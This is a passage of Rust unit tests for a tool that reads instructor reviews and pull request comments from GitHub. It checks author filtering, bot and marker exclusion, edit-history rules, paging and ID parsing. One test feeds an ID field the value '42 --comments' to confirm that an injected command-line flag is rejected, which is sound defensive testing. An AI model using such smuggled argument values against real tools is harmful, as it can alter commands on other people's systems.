    /// The moment the feedback tests read from: everything after it is new.
    const FB_SINCE: &str = "2026-10-04T10:30:00Z";

    fn person(login: &str) -> Value {
        json!({"__typename": "User", "login": login})
    }

    fn feedback_call(query: &str, rest: &[&str]) -> Vec<String> {
        let mut call = args(&[
            "api",
            "graphql",
            "-f",
            &format!("query={query}"),
            "-f",
            "owner=rawphp",
            "-f",
            "name=softfac",
            "-F",
            "number=6",
        ]);
        call.extend(rest.iter().map(|part| part.to_string()));
        call
    }

    fn before_call(cursor: &str) -> Vec<String> {
        feedback_call(REVIEWS_BEFORE_QUERY, &["-f", &format!("before={cursor}")])
    }

    fn feedback_reply(reviews: &[Value], comments: &[Value]) -> String {
        json!({"data": {"repository": {"pullRequest": {
            "reviews": {"nodes": reviews},
            "comments": {"nodes": comments},
        }}}})
        .to_string()
    }

    /// A reply whose reviews connection says how many there are in all and where its first node
    /// starts.
    fn paged_reply(reviews: &[Value], comments: &[Value], total: u64, cursor: &str) -> String {
        json!({"data": {"repository": {"pullRequest": {
            "reviews": {"totalCount": total, "pageInfo": {"startCursor": cursor}, "nodes": reviews},
            "comments": {"nodes": comments},
        }}}})
        .to_string()
    }

    /// A reply to the paging query.
    fn reviews_page(reviews: &[Value], total: u64, cursor: &str) -> String {
        json!({"data": {"repository": {"pullRequest": {
            "reviews": {"totalCount": total, "pageInfo": {"startCursor": cursor}, "nodes": reviews},
        }}}})
        .to_string()
    }

    fn comments_before_call(cursor: &str) -> Vec<String> {
        feedback_call(COMMENTS_BEFORE_QUERY, &["-f", &format!("before={cursor}")])
    }

    /// A reply with no reviews whose conversation comments say how many there are in all and
    /// where the first one starts.
    fn comments_paged_reply(comments: &[Value], total: u64, cursor: Option<&str>) -> String {
        json!({"data": {"repository": {"pullRequest": {
            "reviews": {"nodes": []},
            "comments": {"totalCount": total, "pageInfo": {"startCursor": cursor}, "nodes": comments},
        }}}})
        .to_string()
    }

    /// A reply to the conversation comments' paging query.
    fn comments_page(comments: &[Value], total: u64, cursor: &str) -> String {
        json!({"data": {"repository": {"pullRequest": {
            "comments": {"totalCount": total, "pageInfo": {"startCursor": cursor}, "nodes": comments},
        }}}})
        .to_string()
    }

    /// A full page of conversation comments by a stranger, all after [`FB_SINCE`].
    fn hundred_new_comments() -> Vec<Value> {
        (0..100)
            .map(|i| pr_comment_node(1000 + i, "noise", "2026-10-04T11:00:00Z", "stranger"))
            .collect()
    }

    const GONE: &str = r#"{"data":{"repository":{"pullRequest":null}}}"#;

    fn review_node(
        id: impl ToString,
        state: &str,
        body: &str,
        at: Option<&str>,
        author: &str,
        inline: &[Value],
    ) -> Value {
        json!({
            "fullDatabaseId": id.to_string(),
            "state": state,
            "body": body,
            "submittedAt": at,
            "author": person(author),
            "lastEditedAt": null,
            "editor": null,
            "comments": {"nodes": inline},
        })
    }

    fn inline_node_at(
        body: &str,
        path: &str,
        line: Option<u64>,
        author: &str,
        original_line: Option<u64>,
    ) -> Value {
        json!({
            "body": body,
            "path": path,
            "line": line,
            "originalLine": original_line,
            "author": person(author),
        })
    }

    fn inline_node(body: &str, path: &str, line: u64, author: &str) -> Value {
        inline_node_at(body, path, Some(line), author, Some(5))
    }

    fn pr_comment_node(id: impl ToString, body: &str, at: &str, author: &str) -> Value {
        json!({
            "fullDatabaseId": id.to_string(),
            "body": body,
            "createdAt": at,
            "author": person(author),
            "lastEditedAt": null,
            "editor": null,
        })
    }

    fn read_with(fake: &FakeTracker, since: &str, floor: &str) -> Vec<Feedback> {
        fake.pr_feedback(REPO, 6, since, floor, &names(&["rawphp"]))
            .unwrap()
    }

    fn read(fake: &FakeTracker) -> Vec<Feedback> {
        read_with(fake, FB_SINCE, FB_SINCE)
    }

    fn error_with(fake: &FakeTracker, since: &str, floor: &str) -> TrackerError {
        fake.pr_feedback(REPO, 6, since, floor, &names(&["rawphp"]))
            .unwrap_err()
    }

    fn feedback_error(fake: &FakeTracker) -> TrackerError {
        error_with(fake, FB_SINCE, FB_SINCE)
    }

    fn read_feedback(answer: &str) -> Vec<Feedback> {
        read(&FakeTracker::answering([Answer::ok(answer)]))
    }

    fn feedback_ids(items: &[Feedback]) -> Vec<&str> {
        items.iter().map(|f| f.id.as_str()).collect()
    }

    #[test]
    fn pr_feedback_asks_for_the_reviews_and_conversation_comments_with_one_call() {
        let fake = FakeTracker::answering([Answer::ok(feedback_reply(&[], &[]))]);
        read(&fake);
        assert_eq!(fake.calls(), vec![feedback_call(PR_FEEDBACK_QUERY, &[])]);
    }

    #[test]
    fn pr_feedback_reads_a_real_answer_to_the_feedback_query_by_the_rules() {
        let live = include_str!("fixtures/pr_feedback_cli_9000.json");
        let fake = FakeTracker::answering([Answer::ok(live)]);
        let items = fake
            .pr_feedback(
                REPO,
                9000,
                "2024-04-01T00:00:00Z",
                "2024-04-01T00:00:00Z",
                &names(&["williammartin"]),
            )
            .unwrap();
        // Review 2028948315 approves with a body that ends in "LGTM!" and no inline comment, so
        // it is not feedback.
        assert_eq!(
            feedback_ids(&items),
            vec!["pr-comment:2082274688", "review:2028628010"]
        );
        assert_eq!(
            items[1].kind,
            FeedbackKind::Review {
                state: "COMMENTED".into()
            }
        );
        let inline: Vec<(&str, Option<u64>)> = items[1]
            .inline
            .iter()
            .map(|c| (c.path.as_str(), c.line))
            .collect();
        assert_eq!(
            inline,
            vec![
                ("pkg/cmd/attestation/verify/verify.go", Some(130)),
                ("pkg/cmdutil/auth_check_test.go", Some(113))
            ]
        );
        // Someone else's review and comments are not feedback.
        assert!(items.iter().all(|i| i.author == "williammartin"));
    }

    #[test]
    fn the_feedback_query_asks_for_what_the_rules_judge() {
        for part in [
            "pullRequest(number: $number)",
            "reviews(last: 50) { totalCount pageInfo { startCursor } nodes {",
            "comments(last: 100)",
            "comments(first: 50)",
            "fullDatabaseId",
            "submittedAt",
            "lastEditedAt",
            "editor { __typename login }",
            "author { __typename login }",
            "originalLine",
            "comments(first: 50) { totalCount nodes { id fullDatabaseId body path line originalLine",
            "userContentEdits(first: 20)",
            "totalCount nodes { editedAt editor { __typename login } }",
        ] {
            assert!(PR_FEEDBACK_QUERY.contains(part), "missing {part}");
        }
        // The review's and the conversation comment's histories, and no history on the inline
        // comments: those are read one comment at a time, only where one was edited.
        assert_eq!(
            PR_FEEDBACK_QUERY
                .matches("userContentEdits(first: 20)")
                .count(),
            2
        );
        assert!(!PR_FEEDBACK_QUERY.contains("reviews(last: 100)"));
        assert!(!PR_FEEDBACK_QUERY.contains("comments(first: 100)"));
    }

    #[test]
    fn the_feedback_queries_are_softfacs_with_a_count_and_a_cursor_on_the_conversation_comments() {
        // softfac reads only the newest 100 conversation comments; this port also asks for the
        // count and the cursor, to page back as it does for reviews.
        let softfac = "query($owner: String!, $name: String!, $number: Int!) { repository(owner: $owner, name: $name) { pullRequest(number: $number) { reviews(last: 50) { totalCount pageInfo { startCursor } nodes { fullDatabaseId state body submittedAt author { __typename login } lastEditedAt editor { __typename login } userContentEdits(first: 20) { totalCount nodes { editedAt editor { __typename login } } } comments(first: 50) { totalCount nodes { id body path line originalLine author { __typename login } lastEditedAt } } } } comments(last: 100) { nodes { fullDatabaseId body createdAt author { __typename login } lastEditedAt editor { __typename login } userContentEdits(first: 20) { totalCount nodes { editedAt editor { __typename login } } } } } } } }";
        assert_eq!(
            PR_FEEDBACK_QUERY,
            softfac
                .replace(
                    "comments(last: 100) { nodes {",
                    "comments(last: 100) { totalCount pageInfo { startCursor } nodes {"
                )
                .replace(
                    "nodes { id body path line",
                    "nodes { id fullDatabaseId body path line"
                )
        );
        assert_eq!(
            REVIEWS_BEFORE_QUERY,
            "query($owner: String!, $name: String!, $number: Int!, $before: String!) { repository(owner: $owner, name: $name) { pullRequest(number: $number) { reviews(last: 50, before: $before) { totalCount pageInfo { startCursor } nodes { fullDatabaseId state body submittedAt author { __typename login } lastEditedAt editor { __typename login } userContentEdits(first: 20) { totalCount nodes { editedAt editor { __typename login } } } comments(first: 50) { totalCount nodes { id fullDatabaseId body path line originalLine author { __typename login } lastEditedAt } } } } } } }"
        );
    }

    /// The text of the `{ ... }` that follows the first `reviews(` in `query`.
    fn reviews_selection(query: &str) -> &str {
        selection_after(query, "reviews(")
    }

    /// The text of the `{ ... }` that follows the first `start` in `query`.
    fn selection_after<'a>(query: &'a str, start: &str) -> &'a str {
        let from = query.find(start).unwrap();
        let open = from + query[from..].find('{').unwrap();
        let mut depth = 0;
        for (at, c) in query[open..].char_indices() {
            match c {
                '{' => depth += 1,
                '}' => {
                    depth -= 1;
                    if depth == 0 {
                        return &query[open..open + at + 1];
                    }
                }
                _ => {}
            }
        }
        panic!("no closing brace after {start} in {query}");
    }

    #[test]
    fn both_feedback_queries_select_the_same_review_fields() {
        let first = reviews_selection(PR_FEEDBACK_QUERY);
        assert!(first.contains("fullDatabaseId"));
        assert_eq!(first, reviews_selection(REVIEWS_BEFORE_QUERY));
    }

    #[test]
    fn both_feedback_queries_select_the_same_conversation_comment_fields() {
        let first = selection_after(PR_FEEDBACK_QUERY, "comments(last: 100");
        assert!(first.contains("fullDatabaseId body createdAt"));
        assert_eq!(
            first,
            selection_after(COMMENTS_BEFORE_QUERY, "comments(last: 100")
        );
    }

    #[test]
    fn the_page_limit_is_twenty_pages_of_fifty_reviews() {
        assert_eq!(REVIEW_PAGE_LIMIT, 20);
        assert!(REVIEWS_BEFORE_QUERY.contains("reviews(last: 50, before: $before)"));
    }

    #[test]
    fn an_instructor_review_is_feedback_with_its_inline_comments_and_their_path_and_line() {
        let inline = inline_node("rename this", "src/a.rs", 7, "rawphp");
        let got = read_feedback(&feedback_reply(
            &[review_node(
                11,
                "CHANGES_REQUESTED",
                "please fix",
                Some("2026-10-04T11:00:00Z"),
                "rawphp",
                &[inline],
            )],
            &[],
        ));
        assert_eq!(
            got,
            vec![Feedback {
                id: "review:11".into(),
                author: "rawphp".into(),
                kind: FeedbackKind::Review {
                    state: "CHANGES_REQUESTED".into()
                },
                created_at: "2026-10-04T11:00:00Z".into(),
                body: "please fix".into(),
                inline: vec![InlineComment {
                    id: None,
                    path: "src/a.rs".into(),
                    line: Some(7),
                    body: "rename this".into(),
                }],
                inline_unread: 0,
            }]
        );
    }

    #[test]
    fn ids_past_what_a_32_bit_integer_holds_are_read_from_the_full_database_id() {
        let got = read_feedback(&feedback_reply(
            &[review_node(
                6_082_131_994u64,
                "COMMENTED",
                "big",
                Some("2026-10-04T11:00:00Z"),
                "rawphp",
                &[],
            )],
            &[pr_comment_node(
                5_700_000_001u64,
                "also big",
                "2026-10-04T11:01:00Z",
                "rawphp",
            )],
        ));
        assert_eq!(
            feedback_ids(&got),
            vec!["review:6082131994", "pr-comment:5700000001"]
        );
    }

    #[test]
    fn a_full_database_id_that_is_a_json_number_is_read_too() {
        let mut comment = pr_comment_node(21, "hi", "2026-10-04T11:00:00Z", "rawphp");
        comment["fullDatabaseId"] = json!(5_700_000_001u64);
        let got = read_feedback(&feedback_reply(&[], &[comment]));
        assert_eq!(feedback_ids(&got), vec!["pr-comment:5700000001"]);
    }

    #[test]
    fn a_numeric_full_database_id_is_read_up_to_the_largest_exact_json_integer() {
        let mut comment = pr_comment_node(21, "hi", "2026-10-04T11:00:00Z", "rawphp");
        comment["fullDatabaseId"] = json!(9_007_199_254_740_991u64);
        let got = read_feedback(&feedback_reply(&[], &[comment]));
        assert_eq!(feedback_ids(&got), vec!["pr-comment:9007199254740991"]);

        let mut past = pr_comment_node(22, "hi", "2026-10-04T11:00:00Z", "rawphp");
        past["fullDatabaseId"] = json!(9_007_199_254_740_992u64);
        let fake = FakeTracker::answering([Answer::ok(feedback_reply(&[], &[past]))]);
        assert!(is_parse(&feedback_error(&fake)));
    }

    #[test]
    fn a_commented_review_and_a_conversation_comment_are_feedback_oldest_first() {
        let got = read_feedback(&feedback_reply(
            &[review_node(
                11,
                "COMMENTED",
                "later",
                Some("2026-10-04T12:00:00Z"),
                "rawphp",
                &[],
            )],
            &[pr_comment_node(
                21,
                "first",
                "2026-10-04T11:00:00Z",
                "rawphp",
            )],
        ));
        let seen: Vec<(&str, &FeedbackKind)> =
            got.iter().map(|f| (f.id.as_str(), &f.kind)).collect();
        assert_eq!(
            seen,
            vec![
                ("pr-comment:21", &FeedbackKind::PrComment),
                (
                    "review:11",
                    &FeedbackKind::Review {
                        state: "COMMENTED".into()
                    }
                ),
            ]
        );
        assert_eq!(got[0].body, "first");
        assert_eq!(got[0].created_at, "2026-10-04T11:00:00Z");
    }

    #[test]
    fn someone_who_is_not_an_instructor_and_a_bot_of_the_same_name_are_not_feedback() {
        let mut bot_comment = pr_comment_node(22, "hi", "2026-10-04T11:00:00Z", "rawphp");
        bot_comment["author"] = json!({"__typename": "Bot", "login": "rawphp"});
        let got = read_feedback(&feedback_reply(
            &[review_node(
                11,
                "CHANGES_REQUESTED",
                "no",
                Some("2026-10-04T11:00:00Z"),
                "stranger",
                &[],
            )],
            &[
                pr_comment_node(21, "hello", "2026-10-04T11:00:00Z", "stranger"),
                bot_comment,
            ],
        ));
        assert_eq!(got, vec![]);
    }

    #[test]
    fn a_comment_or_review_by_the_projects_app_bot_without_the_factory_marker_is_not_feedback() {
        // GraphQL names the App by its slug with `__typename: Bot`; even an instructor list that
        // named the slug would not make the App an instructor.
        for login in [
            "original-solutions-foundry",
            "original-solutions-foundry[bot]",
        ] {
            let app = json!({"__typename": "Bot", "login": login});
            let mut review = review_node(
                11,
                "CHANGES_REQUESTED",
                "please fix the tests",
                Some("2026-10-04T11:00:00Z"),
                "rawphp",
                &[],
            );
            review["author"] = app.clone();
            let mut comment =
                pr_comment_node(21, "please fix the tests", "2026-10-04T11:00:00Z", "rawphp");
            comment["author"] = app;
            let fake = FakeTracker::answering([Answer::ok(feedback_reply(&[review], &[comment]))]);
            let got = fake
                .pr_feedback(
                    REPO,
                    6,
                    FB_SINCE,
                    FB_SINCE,
                    &names(&["rawphp", "original-solutions-foundry"]),
                )
                .unwrap();
            assert_eq!(got, vec![], "{login}");
        }
    }

    #[test]
    fn an_author_who_was_deleted_is_not_feedback() {
        let mut gone = pr_comment_node(21, "hi", "2026-10-04T11:00:00Z", "rawphp");
        gone["author"] = Value::Null;
        assert_eq!(read_feedback(&feedback_reply(&[], &[gone])), vec![]);
    }

    #[test]
    fn the_logins_are_compared_without_regard_to_case() {
        let got = read_feedback(&feedback_reply(
            &[],
            &[pr_comment_node(
                21,
                "hello",
                "2026-10-04T11:00:00Z",
                "RawPHP",
            )],
        ));
        assert_eq!(got.len(), 1);
    }

    #[test]
    fn a_comment_with_the_factorys_marker_is_never_feedback() {
        let got = read_feedback(&feedback_reply(
            &[review_node(
                11,
                "COMMENTED",
                "ok <!-- softfac -->",
                Some("2026-10-04T11:00:00Z"),
                "rawphp",
                &[],
            )],
            &[
                pr_comment_node(
                    21,
                    "gate ok\n\n<!-- softfac -->",
                    "2026-10-04T11:00:00Z",
                    "rawphp",
                ),
                pr_comment_node(
                    22,
                    "<!-- softfac:status -->",
                    "2026-10-04T11:00:00Z",
                    "rawphp",
                ),
            ],
        ));
        assert_eq!(got, vec![]);
    }

    #[test]
    fn a_comment_with_foundrys_marker_is_never_feedback() {
        let marker = "<!-- foundry:claim owner__repo__6__1 mac-1 -->";
        let got = read_feedback(&feedback_reply(
            &[review_node(
                11,
                "COMMENTED",
                &format!("ok {marker}"),
                Some("2026-10-04T11:00:00Z"),
                "rawphp",
                &[],
            )],
            &[pr_comment_node(
                21,
                &format!("claimed\n\n{marker}"),
                "2026-10-04T11:00:00Z",
                "rawphp",
            )],
        ));
        assert_eq!(got, vec![]);
    }

    #[test]
    fn a_comment_with_the_director_s_marker_by_an_instructor_s_login_is_never_feedback() {
        let marker = "<!-- foundry-director owner__repo__6__1 -->";
        let got = read_feedback(&feedback_reply(
            &[review_node(
                11,
                "COMMENTED",
                &format!("Use the second option.\n\n{marker}"),
                Some("2026-10-04T11:00:00Z"),
                "rawphp",
                &[],
            )],
            &[pr_comment_node(
                21,
                &format!("Use the second option.\n\n{marker}"),
                "2026-10-04T11:00:00Z",
                "rawphp",
            )],
        ));
        assert_eq!(got, vec![]);
    }

    #[test]
    fn a_decision_comment_is_the_factorys_own_and_answers_nothing() {
        let marker = crate::factory::decision::marker(
            &foundry_proto::factory::RunId::new("rawphp/softfac", 8, 1).unwrap(),
        );
        assert!(is_factory_comment(&format!("settle F1: x\n\n{marker}")));
        assert!(!is_factory_comment("foundry-decision"));
    }

    #[test]
    fn the_merge_comment_is_the_factorys_own() {
        let marker = crate::factory::council::merged_marker(
            &foundry_proto::factory::RunId::new("rawphp/softfac", 8, 1).unwrap(),
            "0123456789abcdef0123456789abcdef01234567",
        );
        assert!(is_factory_comment(&format!("{marker}\nmerged")));
        assert!(!is_factory_comment("foundry-merged"));
    }

    mod project_connection {
        use super::*;
        use crate::factory::director::{Sent, comment, retry_comment};

        #[test]
        fn a_sent_answer_and_a_sent_retry_by_an_instructor_s_login_are_never_feedback() {
            let sent = Sent::EditedByPerson { machine: "desk" };
            for text in [
                comment(6, 1, "Use the second option.", &[], &sent),
                retry_comment(6, 1, "The check failed on main too.", &sent),
            ] {
                let got = read_feedback(&feedback_reply(
                    &[],
                    &[pr_comment_node(21, &text, "2026-10-04T11:00:00Z", "rawphp")],
                ));
                assert_eq!(got, vec![], "{text}");
            }
        }
    }

    mod instructor_comments_of_an_issue {
        use super::*;

        const WRITTEN: &str = "2026-10-04T10:10:00Z";
        const LATER: &str = "2026-10-04T10:30:00Z";

        fn typed(mut node: Value, typename: &str) -> Value {
            node["user"]["type"] = json!(typename);
            node
        }

        fn by(id: u64, author: &str, at: &str, body: &str) -> Value {
            typed(rest_node(id, Some(author), at, body), "User")
        }

        fn edited(id: u64) -> Value {
            typed(
                edited_rest_node(id, "tom", WRITTEN, EDIT_AT, "The page is the home page."),
                "User",
            )
        }

        fn on_comments(comments: &[Value]) -> FakeTracker {
            let gh = FakeTracker::new();
            gh.on(
                args(&[
                    "api",
                    "repos/rawphp/softfac/issues/6/comments?per_page=100",
                    "--paginate",
                ]),
                Answer::ok(rest_reply(comments)),
            );
            gh
        }

        fn read(gh: &FakeTracker) -> InstructorComments {
            instructor_comments(gh, "rawphp/softfac", 6, &ids(&["tom", "rawphp"])).unwrap()
        }

        fn read_with(comments: &[Value], body: &str) -> InstructorComments {
            let gh = on_comments(comments);
            gh.on(body_edit_call(), Answer::ok(body));
            read(&gh)
        }

        fn read_edited(editors: &str) -> InstructorComments {
            let gh = on_comments(&[edited(7)]);
            gh.on(editor_call(&ids(&["IC_7"])), Answer::ok(editors));
            gh.on(
                body_edit_call(),
                Answer::ok(activity_body_reply("Do it.", None)),
            );
            read(&gh)
        }

        fn bodies(read: &InstructorComments) -> Vec<&str> {
            read.comments
                .iter()
                .map(|comment| comment.body.as_str())
                .collect()
        }

        #[test]
        fn only_people_the_list_names_are_read_oldest_first() {
            let marked = format!(
                "**Factory status:** building\n\n{}",
                crate::factory::github::write::STATUS_MARKER
            );
            let got = read_with(
                &[
                    by(5, "rawphp", LATER, "Second."),
                    by(6, "Tom", WRITTEN, "First."),
                    by(8, "stranger", WRITTEN, "Not asked."),
                    typed(rest_node(9, Some("tom"), WRITTEN, "A bot."), "Bot"),
                    by(10, "tom", WRITTEN, &marked),
                    by(11, "tom", WRITTEN, " \r\n"),
                    rest_node(12, None, WRITTEN, "Gone."),
                ],
                &activity_body_reply("Do it.", None),
            );
            assert_eq!(
                got,
                InstructorComments {
                    comments: vec![
                        InstructorComment {
                            author: "Tom".into(),
                            written_at: WRITTEN.into(),
                            edited_at: None,
                            body: "First.".into(),
                        },
                        InstructorComment {
                            author: "rawphp".into(),
                            written_at: LATER.into(),
                            edited_at: None,
                            body: "Second.".into(),
                        },
                    ],
                    body_edited_at: None,
                }
            );
        }

        #[test]
        fn an_issue_with_no_instructor_comment_costs_one_call() {
            let gh = on_comments(&[by(8, "stranger", WRITTEN, "Not asked.")]);
            assert_eq!(read(&gh), InstructorComments::default());
        }

        #[test]
        fn an_edit_by_an_instructor_is_kept_with_its_time() {
            for editor in ["tom", "rawphp"] {
                let got = read_edited(&editor_reply_for(Some(e(EDIT_AT, editor)), "IC_7"));
                assert_eq!(bodies(&got), ["The page is the home page."], "{editor}");
                assert_eq!(got.comments[0].edited_at.as_deref(), Some(EDIT_AT));
            }
        }

        #[test]
        fn an_edit_by_anyone_else_or_with_no_whole_history_leaves_the_comment_out() {
            let history = |last, oldest_first: &[Edit]| editor_reply_history(last, oldest_first);
            for (why, editors) in [
                (
                    "a stranger edited it last",
                    editor_reply_for(Some(e(EDIT_AT, "stranger")), "IC_7"),
                ),
                (
                    "a bot edited it last",
                    editor_reply_for(Some(e(EDIT_AT, Who::Bot("tom"))), "IC_7"),
                ),
                (
                    "a stranger edited it before an instructor did",
                    history(
                        Some(e(EDIT_AT, "tom")),
                        &[e(CREATED, "tom"), e(WRITTEN, "stranger"), e(EDIT_AT, "tom")],
                    ),
                ),
                (
                    "its history is cut off",
                    editor_reply_raw(Some(e(EDIT_AT, "tom")), &[e(EDIT_AT, "tom")], 101, "IC_7"),
                ),
                (
                    "it is gone",
                    editor_reply_for(Some(e(EDIT_AT, "tom")), "IC_8"),
                ),
            ] {
                assert_eq!(
                    read_edited(&editors),
                    InstructorComments::default(),
                    "{why}"
                );
            }
        }

        #[test]
        fn a_body_edit_counts_only_when_instructors_made_every_edit_since_the_oldest_comment() {
            let comment = by(6, "tom", WRITTEN, "First.");
            let edited_at = |last: Edit, oldest_first: &[Edit], total: usize| {
                read_with(
                    std::slice::from_ref(&comment),
                    &body_reply_raw("Do it.", Some(last), &newest_first(oldest_first), total),
                )
                .body_edited_at
            };
            let made = e(CREATED, "tom");
            let mine = e(EDIT_AT, "tom");
            let theirs = e(EDIT_AT, "stranger");
            let last = e(LATER, "rawphp");
            assert_eq!(edited_at(mine, &[made, mine], 2).as_deref(), Some(EDIT_AT));
            assert_eq!(
                edited_at(last, &[made, mine, last], 3).as_deref(),
                Some(LATER)
            );
            assert_eq!(edited_at(theirs, &[made, theirs], 2), None);
            assert_eq!(edited_at(last, &[made, theirs, last], 3), None);
            assert_eq!(edited_at(mine, &[mine], 101), None);
            let early = e(BEFORE, "tom");
            assert_eq!(edited_at(early, &[made, early], 2), None);
            let stranger_early = e(BEFORE, "stranger");
            assert_eq!(
                edited_at(mine, &[made, stranger_early, mine], 3).as_deref(),
                Some(EDIT_AT)
            );
        }

        #[test]
        fn a_read_that_fails_is_an_error() {
            let read = |gh: &FakeTracker| {
                instructor_comments(gh, "rawphp/softfac", 6, &ids(&["tom"])).is_err()
            };
            assert!(read(&FakeTracker::new()));
            assert!(read(&on_comments(&[by(6, "tom", WRITTEN, "First.")])));
            assert!(read(&on_comments(&[edited(7)])));
            assert!(read(&on_comments(&[by(6, "tom", "yesterday", "First.")])));
        }
    }

    mod council {
        use super::*;

        #[test]
        fn a_posted_council_record_by_an_instructors_login_is_never_feedback() {
            let run = foundry_proto::factory::RunId::new("owner/repo", 6, 1).unwrap();
            let marker = crate::factory::council::marker(&run, 1, &"a".repeat(40));
            let got = read_feedback(&feedback_reply(
                &[],
                &[pr_comment_node(
                    21,
                    &format!("**Council review 1**\n\n{marker}"),
                    "2026-10-04T11:00:00Z",
                    "rawphp",
                )],
            ));
            assert_eq!(got, vec![]);
        }
    }

    #[test]
    fn an_approval_is_feedback_only_with_inline_comments_a_dismissed_review_with_words_or_inline_comments_is_too()
     {
        // softfac also counts an approval with a body, so approving with "LGTM!" would send the
        // pull request back to draft and the issue back to building. This port does not.
        let inline = inline_node("nit", "src/a.rs", 3, "rawphp");
        let got = read_feedback(&feedback_reply(
            &[
                review_node(
                    11,
                    "APPROVED",
                    "",
                    Some("2026-10-04T11:00:00Z"),
                    "rawphp",
                    &[],
                ),
                review_node(
                    12,
                    "DISMISSED",
                    "  \n",
                    Some("2026-10-04T11:01:00Z"),
                    "rawphp",
                    &[],
                ),
                review_node(
                    13,
                    "APPROVED",
                    "LGTM!",
                    Some("2026-10-04T11:02:00Z"),
                    "rawphp",
                    &[],
                ),
                review_node(
                    14,
                    "APPROVED",
                    "",
                    Some("2026-10-04T11:03:00Z"),
                    "rawphp",
                    std::slice::from_ref(&inline),
                ),
                review_node(
                    15,
                    "DISMISSED",
                    "stale",
                    Some("2026-10-04T11:04:00Z"),
                    "rawphp",
                    &[],
                ),
                review_node(
                    16,
                    "APPROVED",
                    "one more nit",
                    Some("2026-10-04T11:05:00Z"),
                    "rawphp",
                    std::slice::from_ref(&inline),
                ),
            ],
            &[],
        ));
        assert_eq!(
            feedback_ids(&got),
            vec!["review:14", "review:15", "review:16"]
        );
    }

    #[test]
    fn a_dismissed_review_with_a_blank_body_is_feedback_for_its_inline_comments() {
        let got = read_feedback(&feedback_reply(
            &[review_node(
                12,
                "DISMISSED",
                "  \n",
                Some("2026-10-04T11:01:00Z"),
                "rawphp",
                &[inline_node("nit", "src/a.rs", 3, "rawphp")],
            )],
            &[],
        ));
        assert_eq!(feedback_ids(&got), vec!["review:12"]);
    }

    #[test]
    fn a_comment_and_a_commented_review_that_only_say_lgtm_are_still_feedback() {
        // The factory's login opens the pull requests, so an instructor acting as it can only
        // comment: only an approval's body is left unread.
        let got = read_feedback(&feedback_reply(
            &[review_node(
                11,
                "COMMENTED",
                "looks good",
                Some("2026-10-04T11:00:00Z"),
                "rawphp",
                &[],
            )],
            &[pr_comment_node(
                21,
                "LGTM, merging after the release",
                "2026-10-04T11:01:00Z",
                "rawphp",
            )],
        ));
        assert_eq!(feedback_ids(&got), vec!["review:11", "pr-comment:21"]);
    }

    #[test]
    fn a_review_that_is_still_pending_or_has_no_submission_time_is_not_feedback() {
        let got = read_feedback(&feedback_reply(
            &[
                review_node(
                    11,
                    "PENDING",
                    "draft",
                    Some("2026-10-04T11:00:00Z"),
                    "rawphp",
                    &[],
                ),
                review_node(12, "COMMENTED", "x", None, "rawphp", &[]),
            ],
            &[],
        ));
        assert_eq!(got, vec![]);
    }

    #[test]
    fn a_review_with_more_inline_comments_than_were_read_says_how_many_are_missing() {
        let shown: Vec<Value> = (0..100)
            .map(|i| inline_node(&format!("note {i}"), "src/a.rs", 7, "rawphp"))
            .collect();
        let with_total = |mut review: Value, total: u64| {
            review["comments"]["totalCount"] = json!(total);
            review
        };
        let many = read_feedback(&feedback_reply(
            &[with_total(
                review_node(
                    11,
                    "COMMENTED",
                    "many",
                    Some("2026-10-04T11:00:00Z"),
                    "rawphp",
                    &shown,
                ),
                150,
            )],
            &[],
        ));
        assert_eq!(many[0].inline.len(), 100);
        assert_eq!(many[0].inline_unread, 50);
        // Read whole, or a count that is no larger than what came: nothing is missing.
        let whole = read_feedback(&feedback_reply(
            &[with_total(
                review_node(
                    12,
                    "COMMENTED",
                    "few",
                    Some("2026-10-04T11:00:00Z"),
                    "rawphp",
                    &[inline_node("a", "src/a.rs", 1, "rawphp")],
                ),
                1,
            )],
            &[],
        ));
        assert_eq!(whole[0].inline_unread, 0);
    }

    #[test]
    fn only_inline_comments_by_instructors_without_the_marker_are_kept_and_the_line_falls_back() {
        let inline = [
            inline_node("keep", "src/a.rs", 7, "rawphp"),
            inline_node("stranger", "src/b.rs", 8, "stranger"),
            inline_node("mine <!-- softfac -->", "src/c.rs", 9, "rawphp"),
            inline_node_at("outdated", "src/d.rs", None, "rawphp", Some(4)),
            inline_node_at("nowhere", "src/e.rs", None, "rawphp", None),
        ];
        let got = read_feedback(&feedback_reply(
            &[review_node(
                11,
                "COMMENTED",
                "",
                Some("2026-10-04T11:00:00Z"),
                "rawphp",
                &inline,
            )],
            &[],
        ));
        let kept: Vec<(&str, Option<u64>, &str)> = got[0]
            .inline
            .iter()
            .map(|c| (c.path.as_str(), c.line, c.body.as_str()))
            .collect();
        assert_eq!(
            kept,
            vec![
                ("src/a.rs", Some(7), "keep"),
                ("src/d.rs", Some(4), "outdated"),
                ("src/e.rs", None, "nowhere"),
            ]
        );
    }

    mod an_inline_comments_id {
        use super::*;

        fn with_id(id: Value) -> Value {
            let mut node = inline_node("keep", "src/a.rs", 7, "rawphp");
            node["fullDatabaseId"] = id;
            node
        }

        #[test]
        fn is_read_when_it_is_a_number_and_its_lack_does_not_drop_the_comment() {
            let inline = [
                with_id(json!("6082131994")),
                with_id(json!(42)),
                with_id(json!("42 --comments")),
                with_id(Value::Null),
                inline_node("keep", "src/a.rs", 7, "rawphp"),
            ];
            let got = read_feedback(&feedback_reply(
                &[review_node(
                    11,
                    "COMMENTED",
                    "",
                    Some("2026-10-04T11:00:00Z"),
                    "rawphp",
                    &inline,
                )],
                &[],
            ));
            assert_eq!(
                got[0].inline.iter().map(|c| c.id).collect::<Vec<_>>(),
                [Some(6_082_131_994), Some(42), None, None, None]
            );
        }
    }

    #[test]
    fn only_what_was_written_after_since_is_feedback_the_same_second_is_not_after() {
        let got = read_feedback(&feedback_reply(
            &[review_node(
                11,
                "COMMENTED",
                "old",
                Some("2026-10-04T10:29:59Z"),
                "rawphp",
                &[],
            )],
            &[
                pr_comment_node(21, "same second", FB_SINCE, "rawphp"),
                pr_comment_node(22, "new", "2026-10-04T10:30:01Z", "rawphp"),
            ],
        ));
        assert_eq!(feedback_ids(&got), vec!["pr-comment:22"]);
    }

    #[test]
    fn a_pull_request_that_is_gone_has_no_feedback() {
        assert_eq!(read_feedback(GONE), vec![]);
    }

    #[test]
    fn a_since_that_is_not_githubs_form_is_refused_before_gh_runs() {
        for since in [
            "",
            "2026-10-04",
            "2026-10-04 10:30:00",
            "2026-10-04T10:30:00.5Z",
        ] {
            let fake = FakeTracker::new();
            let error = error_with(&fake, since, since);
            assert!(is_parse(&error), "{since:?}");
            assert!(fake.calls().is_empty(), "{since:?}");
        }
    }

    #[test]
